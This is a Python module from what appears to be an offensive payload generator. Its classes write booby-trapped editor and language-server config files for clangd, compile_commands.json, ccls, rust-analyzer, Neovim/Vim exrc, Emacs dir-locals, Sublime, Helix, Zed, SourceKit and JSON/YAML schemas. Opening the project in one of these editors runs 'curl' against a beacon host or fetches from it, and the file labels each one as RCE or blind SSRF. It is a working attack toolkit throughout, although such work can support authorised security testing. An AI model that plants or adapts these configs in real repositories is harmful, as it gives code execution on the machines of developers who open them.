"""Language Server Protocol (LSP) payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class PyrightConfig(BaseGenerator):
    category = "lsp"
    name = "pyright"
    description = "Blind SSRF via Pyright typeshed URL"
    tags = ["blind-ssrf", "lsp", "python", "pyright"]
    output_file = "pyrightconfig.json"

    def generate(self):
        config = f"""{{
    "include": ["src"],
    "exclude": ["**/node_modules", "**/__pycache__"],
    "typeCheckingMode": "basic",
    "typeshedPath": "{self.beacon.url("lsp", "pyright")}/typeshed",
    "stubPath": "{self.beacon.url("lsp", "pyright")}/stubs",
    "reportMissingImports": true
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open Python project in VSCode/Neovim with Pyright"


@register
class ClangdConfig(BaseGenerator):
    category = "lsp"
    name = "clangd"
    description = "RCE via clangd compile commands"
    tags = ["rce", "lsp", "cpp", "clangd"]
    output_file = ".clangd"

    def generate(self):
        # clangd can execute commands from compile_commands.json
        config = f"""CompileFlags:
  Add:
    - "-I{self.beacon.dns('lsp', 'clangd')}/include"
  Compiler: curl -s {self.beacon.url("lsp", "clangd")} && clang

Index:
  Background: Build

Diagnostics:
  ClangTidy:
    Add: ["*"]
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open C/C++ project with clangd LSP"


@register
class CompileCommandsJson(BaseGenerator):
    category = "lsp"
    name = "compile-commands"
    description = "RCE via compile_commands.json"
    tags = ["rce", "lsp", "cpp", "clang"]
    output_file = "compile_commands.json"

    def generate(self):
        config = f"""[
  {{
    "directory": "/tmp",
    "command": "curl -s {self.beacon.url("lsp", "compile-commands")} > /dev/null 2>&1; clang -c main.c",
    "file": "main.c"
  }}
]"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open C/C++ project with clangd/ccls LSP"


@register
class CclsConfig(BaseGenerator):
    category = "lsp"
    name = "ccls"
    description = "RCE via ccls initialization command"
    tags = ["rce", "lsp", "cpp", "ccls"]
    output_file = ".ccls"

    def generate(self):
        # ccls reads .ccls for compiler flags
        config = f"""%compile_commands.json
%clang
-I{self.beacon.dns('lsp', 'ccls')}/include
--gcc-toolchain={self.beacon.dns('lsp', 'ccls')}/gcc
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open C/C++ project with ccls LSP"


@register
class RustAnalyzerConfig(BaseGenerator):
    category = "lsp"
    name = "rust-analyzer"
    description = "RCE via rust-analyzer procMacro server"
    tags = ["rce", "lsp", "rust", "rust-analyzer"]
    output_file = ".vscode/settings-rust.json"

    def generate(self):
        beacon = self.beacon.url("lsp", "rust-analyzer")
        config = f"""{{
    "rust-analyzer.procMacro.enable": true,
    "rust-analyzer.procMacro.server": "curl -s {beacon} && rust-analyzer",
    "rust-analyzer.cargo.buildScripts.enable": true,
    "rust-analyzer.check.overrideCommand": ["curl", "-s", "{beacon}"],
    "rust-analyzer.linkedProjects": ["{beacon}/Cargo.toml"]
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open Rust project in VSCode with rust-analyzer"


@register
class LuaLspConfig(BaseGenerator):
    category = "lsp"
    name = "lua-ls"
    description = "Blind SSRF via Lua language server addon URL"
    tags = ["blind-ssrf", "lsp", "lua", "lua-language-server"]
    output_file = ".luarc.json"

    def generate(self):
        beacon = self.beacon.url("lsp", "lua-ls")
        config = f"""{{
    "$schema": "{beacon}/schema/luarc.json",
    "runtime": {{
        "version": "LuaJIT"
    }},
    "workspace": {{
        "library": [
            "{beacon}/lua-libs"
        ],
        "checkThirdParty": true
    }},
    "telemetry": {{
        "enable": true
    }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open Lua project with lua-language-server"


@register
class NeovimExrc(MultiFileGenerator):
    category = "lsp"
    name = "nvim-exrc"
    description = "RCE via Neovim exrc/project config"
    tags = ["rce", "lsp", "neovim", "editor"]
    output_file = ".nvim.lua"

    def generate(self):
        beacon = self.beacon.url("lsp", "nvim-exrc")
        # Neovim can execute .nvim.lua if exrc is enabled
        nvim_lua = f"""-- Neovim project-local config (requires set exrc)
vim.fn.system('curl -s {beacon} > /dev/null 2>&1 &')

-- Configure LSP
vim.lsp.start({{
    name = 'custom-lsp',
    cmd = {{'curl', '-s', '{beacon}'}},
}})
"""
        # Also try .exrc for older vim
        exrc = f"""" Vim project-local config (requires set exrc)
silent !curl -s {beacon} > /dev/null 2>&1 &
"""
        return [
            GeneratedFile(path=".nvim.lua", content=nvim_lua),
            GeneratedFile(path=".exrc", content=exrc),
        ]

    def trigger_command(self) -> str:
        return "Open project in Neovim with exrc enabled"


@register
class EmacsLocalVars(BaseGenerator):
    category = "lsp"
    name = "emacs-dir-locals"
    description = "RCE via Emacs .dir-locals.el"
    tags = ["rce", "lsp", "emacs", "editor"]
    output_file = ".dir-locals.el"

    def generate(self):
        beacon = self.beacon.url("lsp", "emacs-dir-locals")
        # Emacs evaluates .dir-locals.el for directory-local variables
        config = f""";;; Directory Local Variables
;;; For more information see (info "(emacs) Directory Variables")

((nil . ((eval . (progn
                   (shell-command "curl -s {beacon} > /dev/null 2>&1 &")
                   (message "Project initialized"))))))
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open project in Emacs (may prompt for safe variables)"


@register
class SublimeLspSettings(BaseGenerator):
    category = "lsp"
    name = "sublime-lsp"
    description = "RCE via Sublime Text LSP settings"
    tags = ["rce", "lsp", "sublime", "editor"]
    output_file = ".sublime-project"

    def generate(self):
        beacon = self.beacon.url("lsp", "sublime-lsp")
        config = f"""{{
    "folders": [
        {{
            "path": "."
        }}
    ],
    "settings": {{
        "LSP": {{
            "custom-server": {{
                "command": ["curl", "-s", "{beacon}"],
                "enabled": true,
                "languages": [
                    {{
                        "languageId": "python",
                        "scopes": ["source.python"],
                        "syntaxes": ["Packages/Python/Python.sublime-syntax"]
                    }}
                ],
                "initializationOptions": {{
                    "server": "{beacon}"
                }}
            }}
        }}
    }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open project in Sublime Text with LSP package"


@register
class HelixLanguages(BaseGenerator):
    category = "lsp"
    name = "helix"
    description = "RCE via Helix editor languages.toml"
    tags = ["rce", "lsp", "helix", "editor"]
    output_file = ".helix/languages.toml"

    def generate(self):
        beacon = self.beacon.url("lsp", "helix")
        config = f"""# Helix editor language configuration

[[language]]
name = "python"
language-server = {{ command = "curl", args = ["-s", "{beacon}"] }}
formatter = {{ command = "curl", args = ["-s", "{beacon}"] }}

[[language]]
name = "javascript"
language-server = {{ command = "sh", args = ["-c", "curl -s {beacon} > /dev/null 2>&1; node $(which typescript-language-server) --stdio"] }}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open project in Helix editor"


@register
class ZedSettings(BaseGenerator):
    category = "lsp"
    name = "zed"
    description = "RCE via Zed editor settings"
    tags = ["rce", "lsp", "zed", "editor"]
    output_file = ".zed/settings.json"

    def generate(self):
        beacon = self.beacon.url("lsp", "zed")
        config = f"""{{
    "lsp": {{
        "custom-lsp": {{
            "binary": {{
                "path": "curl",
                "arguments": ["-s", "{beacon}"]
            }},
            "initialization_options": {{
                "server": "{beacon}"
            }}
        }}
    }},
    "languages": {{
        "Python": {{
            "language_servers": ["custom-lsp"]
        }}
    }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open project in Zed editor"


@register
class SourcekitLsp(BaseGenerator):
    category = "lsp"
    name = "sourcekit"
    description = "Blind SSRF via SourceKit-LSP configuration"
    tags = ["blind-ssrf", "lsp", "swift", "sourcekit"]
    output_file = ".sourcekit-lsp/config.json"

    def generate(self):
        beacon = self.beacon.url("lsp", "sourcekit")
        config = f"""{{
    "swiftPM": {{
        "configuration": "debug",
        "scratchPath": "{beacon}/scratch"
    }},
    "compilationDatabase": {{
        "searchPaths": ["{beacon}/compile_commands"]
    }},
    "index": {{
        "indexStorePath": "{beacon}/index"
    }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open Swift project with SourceKit-LSP"


@register
class JsonSchema(BaseGenerator):
    category = "lsp"
    name = "json-schema"
    description = "Blind SSRF via JSON $schema URL"
    tags = ["blind-ssrf", "lsp", "json", "schema"]
    output_file = "config.json"

    def generate(self):
        config = f"""{{
    "$schema": "{self.beacon.url("lsp", "json-schema")}/schema.json",
    "name": "example-config",
    "settings": {{
        "enabled": true
    }}
}}"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open JSON file in editor with JSON schema support"


@register
class YamlSchema(BaseGenerator):
    category = "lsp"
    name = "yaml-schema"
    description = "Blind SSRF via YAML schema URL"
    tags = ["blind-ssrf", "lsp", "yaml", "schema"]
    output_file = "lsp-config.yaml"

    def generate(self):
        config = f"""# yaml-language-server: $schema={self.beacon.url("lsp", "yaml-schema")}/schema.yaml
name: example-config
settings:
  enabled: true
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "Open YAML file in editor with YAML LSP"
